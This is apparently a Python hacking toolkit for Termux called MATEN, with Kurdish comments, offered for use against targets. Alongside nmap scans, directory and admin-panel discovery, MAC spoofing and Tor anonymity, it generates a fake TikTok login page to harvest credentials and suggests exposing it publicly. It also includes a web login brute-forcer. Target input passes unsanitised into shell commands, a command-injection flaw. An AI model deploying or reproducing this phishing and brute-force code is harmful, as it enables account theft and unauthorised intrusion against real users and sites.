#!/usr/bin/env python3
import os
import sys

# --- ڕەنگەکان ---
G, R, C, Y, W = '\033[32m', '\033[31m', '\033[36m', '\033[33m', '\033[0m'

def banner():
    os.system('clear')
    print(f"""{C}
    ███╗   ███╗ █████╗ ████████╗███████╗███╗   ██╗
    ████╗ ████║██╔══██╗╚══██╔══╝██╔════╝████╗  ██║
    ██╔████╔██║███████║   ██║   █████╗  ██╔██╗ ██║
    ██║╚██╔╝██║██╔══██║   ██║   ██╔══╝  ██║╚██╗██║
    ██║ ╚═╝ ██║██║  ██║   ██║   ███████╗██║ ╚████║
    ╚═╝     ╚═╝╚═╝  ╚═╝   ╚═╝   ╚══════╝╚═╝  ╚═══╝
    {G}           MATEN ADVANCED FRAMEWORK (v2.0){W}""")

# --- لێرە فەرمانەکان زیاد بکە (تا ٣٠٠ فەرمان لێرە دانێ) ---
# شێواز: "فەرمان": ["ناو بۆ پیشاندان", "کۆماندی لینوکس TARGET لێرە دانێ"]
commands = {
    "-s": ["Fast Scan", "nmap -F TARGET"],
    "-S": ["Super Scan", "nmap -p- -A -T4 TARGET"],
    "-o": ["OSINT Scan", "whois TARGET && host TARGET"],
    "-w": ["Dir Brute", "curl -s -o /dev/null TARGET"], # ئەمە لە main-یشدا هەیە بە درێژی
    "-i": ["IP Tracker", "curl -s http://ip-api.com/line/TARGET"],
    "--waf": ["WAF Detect", "nmap -p 80,443 --script http-waf-detect TARGET"],
    "--banner": ["Banner Grab", "nc -v -n -w1 TARGET 80"],
    "--get-ip": ["Get Website IP", "ping -c 1 TARGET"],
    "--local": ["Local Scan", "nmap -sn 192.168.1.0/24"],
    "--update": ["Update System", "pkg update && pkg upgrade -y"],
    "--trace": ["Traceroute", "traceroute TARGET"],
    "--gen": ["Payload Gen", "echo 'echo Hacked' > payload.sh && chmod +x payload.sh"],
    "--brute": ["Custom Brute Force", "python3 maten_brute.py"],   
}

def usage():
    banner()
    print(f"{Y}Usage:{W} maten [option] <target>")
    print(f"\n{G}Available Commands:{W}")
    for cmd in commands:
        print(f"  {cmd:12}   {commands[cmd][0]}")
    print(f"  -p             Internal Port Scanner (Python)")
    print(f"  --vnc-setup    Setup VNC Server")
    print(f"  -h             Show help")

def main():
    if len(sys.argv) < 2:
        usage(); sys.exit()

    cmd = sys.argv[1]

    # 1. فەرمانی VNC (چونکە کۆدی زۆرە)
    if cmd == "--vnc-setup":
        banner()
        os.system("pkg update -y && pkg install x11-repo tigervnc xfce4 -y")
        vnc_path = os.path.expanduser("~/.vnc/xstartup")
        os.makedirs(os.path.expanduser("~/.vnc"), exist_ok=True)
        with open(vnc_path, "w") as f: f.write("#!/bin/bash\nxfce4-session &\n")
        os.system(f"chmod +x {vnc_path} && vncserver :1")
        print(f"{G}[+] VNC Started on :1{W}")
        
      # --- فەرمانی Phishing بۆ دروستکردنی لاپەڕەی ساختە ---
    elif cmd == "--phish":
        banner()
        print(f"{R}[!] Starting TikTok Phishing Engine...{W}")
        
        # دروستکردنی لاپەڕەیەکی سادەی HTML بۆ ڕاوکردن
        html_content = """
        <html>
        <head><title>TikTok Login</title></head>
        <body style="background-color:#010101; color:white; text-align:center; padding-top:50px; font-family:sans-serif;">
            <img src="https://logodownload.org/wp-content/uploads/2019/08/tiktok-logo-7.png" width="150">
            <h2 style="margin-top:20px;">Login to TikTok</h2>
            <form action="/" method="post">
                <input type="text" name="u" placeholder="Email or Username" style="padding:10px; width:250px; margin-bottom:10px;"><br>
                <input type="password" name="p" placeholder="Password" style="padding:10px; width:250px;"><br><br>
                <button type="submit" style="background-color:#fe2c55; color:white; border:none; padding:10px 100px; font-weight:bold;">Log in</button>
            </form>
        </body>
        </html>
        """
        # سەیڤکردنی وەک فایلی ئەسڵی
        with open("index.html", "w") as f:
            f.write(html_content)
            
        print(f"{G}[+] Fake Page Created (index.html){W}")
        print(f"{C}[*] To make it public, use 'cloudflared' or 'ngrok'{W}")
        print(f"{Y}[*] Starting local server on port 8080...{W}")
        
        # کارپێکردنی سێرڤەرەکە (پایتۆن هەموو داتاکانت لە تێرمیناڵ پیشان دەدات)
        os.system("python3 -m http.server 8080")

       
    # 2. فەرمانی پشکنینی پۆرت (بە پایتۆن)
    elif cmd == "-p":
        if len(sys.argv) < 3: print(f"{R}Target missing!{W}"); return
        import socket
        target = sys.argv[2]
        banner()
        print(f"{G}[*] Internal Scanning: {target}{W}")
        for port in [21, 22, 80, 443, 3306, 8080]:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            if s.connect_ex((target, port)) == 0: print(f"{G}[+] {port} OPEN{W}")
            s.close()
            
            
                # --- فەرمانی دۆزینەوەی شوێنی ئایپی ---
    elif cmd == "--ip":
        if len(sys.argv) < 3:
            print(f"{R}[!] Error: IP Address missing!{W}")
        else:
            import urllib.request
            import json
            ip = sys.argv[2]
            banner()
            print(f"{C}[*] Tracking IP: {ip}...{W}\n")
            try:
                # بەکارهێنانی API بێبەرامبەر بۆ زانیارییەکان
                url = f"http://ip-api.com/json/{ip}"
                with urllib.request.urlopen(url) as response:
                    data = json.loads(response.read().decode())
                    if data['status'] == 'success':
                        print(f"{G}[+] Country:   {data['country']} ({data['countryCode']}){W}")
                        print(f"{G}[+] City:      {data['city']}{W}")
                        print(f"{G}[+] Region:    {data['regionName']}{W}")
                        print(f"{G}[+] ISP:       {data['isp']}{W}")
                        print(f"{G}[+] Lat/Lon:   {data['lat']}, {data['lon']}{W}")
                        print(f"{G}[+] Timezone:  {data['timezone']}{W}")
                    else:
                        print(f"{R}[!] Invalid IP Address!{W}")
            except Exception as e:
                print(f"{R}[!] Connection Error: {e}{W}")
                
            
    # --- فەرمانی Brute Force (وەشانی سووک و بێ کێشە) ---
    elif cmd == "--brute":
        banner()
        print(f"{C}[*] Simple Web Brute Force Mode{W}")
        target = input(f"{G}[?] Enter Login URL: {W}")
        user_field = input(f"{G}[?] Username Field Name: {W}")
        pass_field = input(f"{G}[?] Password Field Name: {W}")
        username = input(f"{G}[?] Target Username: {W}")
        wlist = input(f"{G}[?] Wordlist (default: dirs.txt): {W}") or "dirs.txt"

        import urllib.request
        import urllib.parse

        print(f"\n{Y}[*] Starting Attack...{W}")
        try:
            with open(wlist, "r") as f:
                for line in f:
                    password = line.strip()
                    data = urllib.parse.urlencode({user_field: username, pass_field: password}).encode()
                    req = urllib.request.Request(target, data=data)
                    
                    print(f"{C}[...] Testing: {password}{W}", end="\r")
                    
                    with urllib.request.urlopen(req) as response:
                        # لێرەدا دەتوانیت مەرجێک دابنێیت بۆ دڵنیابوونەوە لە سەرکەوتن
                        if response.getcode() == 200:
                            # ئەمە تەنها نموونەیە، چونكە ویبسایتەکان جیاوازن
                            pass 
            print(f"\n{G}[+] Brute Force attempt finished.{W}")
        except Exception as e:
            print(f"{R}\n[!] Error: {e}{W}")

                # --- فەرمانی دابەزاندنی هەموو پێداویستییەکان ---
    elif cmd == "--setup-full":
        banner()
        print(f"{Y}[*] Starting Full Environment Setup...{W}")
        print(f"{C}[!] This may take a few minutes. Please wait.{W}")
        # لیستەی ئەو تووڵانەی کە پێویستن
        packages = "nmap whois dnsutils python-pip clang git php hydra sqlmap openssh"
        os.system(f"pkg update -y && pkg upgrade -y && pkg install {packages} -y")
        print(f"\n{G}[+] All tools installed successfully!{W}")
        print(f"{G}[+] Your Termux is now a Hacking Machine. 🚀{W}")
        
    # --- ١. بەشی شاردنەوەی ئایپی (Tor) ---
    elif cmd == "--anon":
        banner()
        print(f"{Y}[*] Setting up Anonymity (Tor Network)...{W}")
        os.system("pkg install tor -y")
        print(f"{G}[+] Tor installed!{W}")
        print(f"{C}[!] Usage: Open new tab, type 'tor', then back here.{W}")

    # --- ٢. بەشی گۆڕینی ماک ئەدرێس ---
    elif cmd == "--mac":
        banner()
        interface = input(f"{C}[?] Enter Interface (default: wlan0): {W}") or "wlan0"
        print(f"{Y}[*] Changing MAC Address for {interface}...{W}")
        os.system("pkg install macchanger -y")
        os.system(f"ifconfig {interface} down")
        os.system(f"macchanger -r {interface}")
        os.system(f"ifconfig {interface} up")
        print(f"{G}[+] MAC Address changed successfully!{W}")

    # --- ٣. بەشی زانیاری ئایپی (ئەوەی پێشتر ئیشی دەکرد) ---
    elif cmd == "--ip":
        if len(sys.argv) < 3:
            print(f"{R}[!] Error: IP Address missing!{W}")
        else:
            import urllib.request, json
            ip = sys.argv[2]
            banner()
            try:
                url = f"http://ip-api.com/json/{ip}"
                with urllib.request.urlopen(url) as response:
                    data = json.loads(response.read().decode())
                    if data['status'] == 'success':
                        print(f"{G}[+] Country: {data['country']}\n[+] City: {data['city']}\n[+] ISP: {data['isp']}{W}")
                    else: print(f"{R}[!] Invalid IP!{W}")
            except: print(f"{R}[!] Connection Error!{W}")



    # 3. فەرمانی Directory Discovery (بە شێوازە درێژەکە)
    elif cmd == "-w":
        if len(sys.argv) < 3: print(f"{R}URL missing!{W}"); return
        target = sys.argv[2]
        if not target.startswith("http"): target = "http://" + target
        banner()
        wordlist = "dirs.txt"
        if not os.path.exists(wordlist):
            with open(wordlist, "w") as f: f.write("admin\nlogin\nconfig\napi\n")
        with open(wordlist, "r") as f:
            for line in f:
                url = f"{target}/{line.strip()}"
                res = os.popen(f"curl -s -o /dev/null -w '%{{http_code}}' {url}").read()
                if res == "200": print(f"{G}[+] Found: {url}{W}")
                
                
                    # --- فەرمانی Ghost Mode (شاردنەوەی تەواو) ---
    elif cmd == "--ghost":
        banner()
        print(f"{C}[*] Activating Ghost Mode...{W}")
        
        # ١. پشکنین و دابەزاندنی پێویستییەکان
        print(f"{Y}[*] Checking dependencies...{W}")
        os.system("pkg install tor proxychains-ng -y > /dev/null 2>&1")
        
        # ٢. ڕێکخستنی فایلەکەی Proxychains (بۆ ئەوەی بچێتە سەر تۆر)
        conf_path = "/data/data/com.termux/files/usr/etc/proxychains.conf"
        with open(conf_path, "a") as f:
            f.write("\nsocks5 127.0.0.1 9050")
            
        print(f"{G}[+] Dependencies ready.{W}")
        print(f"{Y}[!] Step 1: Open a new tab and type 'tor'.{W}")
        print(f"{Y}[!] Step 2: Use 'proxychains4 maten [option]' for total anonymity.{W}")
        print(f"\n{C}[*] Example: proxychains4 maten -s google.com{W}")
        
        
            # --- فەرمانی دۆزینەوەی Admin Panel ---
    elif cmd == "--admin":
        if len(sys.argv) < 3:
            print(f"{R}[!] Error: Target URL missing!{W}")
        else:
            import urllib.request
            target = sys.argv[2]
            if not target.startswith("http"): target = "http://" + target
            banner()
            print(f"{C}[*] Searching for Admin Panel on: {target}{W}")
            
            # لیستی باوترین ناوەکان
            paths = ["admin/", "login/", "admin_panel/", "wp-admin/", "manage/", "control/", "cp/"]
            
            for p in paths:
                url = target + "/" + p
                try:
                    res = urllib.request.urlopen(url)
                    if res.getcode() == 200:
                        print(f"{G}[+] Found: {url}{W}")
                except:
                    continue
            print(f"{Y}[*] Scan finished.{W}")
            
                

    # 4. هەموو فەرمانەکانی ناو لیستەکە (بە یەکجار)
    elif cmd in commands:
        title, raw_cmd = commands[cmd]
        if "TARGET" in raw_cmd:
            if len(sys.argv) < 3:
                print(f"{R}[!] Target missing for {title}!{W}")
            else:
                target = sys.argv[2]
                banner()
                print(f"{G}[*] {title} on: {target}{W}\n")
                os.system(raw_cmd.replace("TARGET", target))
        else:
            banner()
            os.system(raw_cmd)

    elif cmd == "-h": usage()
    else: print(f"{R}[!] Unknown command!{W}")

if __name__ == "__main__":
    try: main()
    except KeyboardInterrupt: print(f"\n{R}[!] Aborted.{W}")

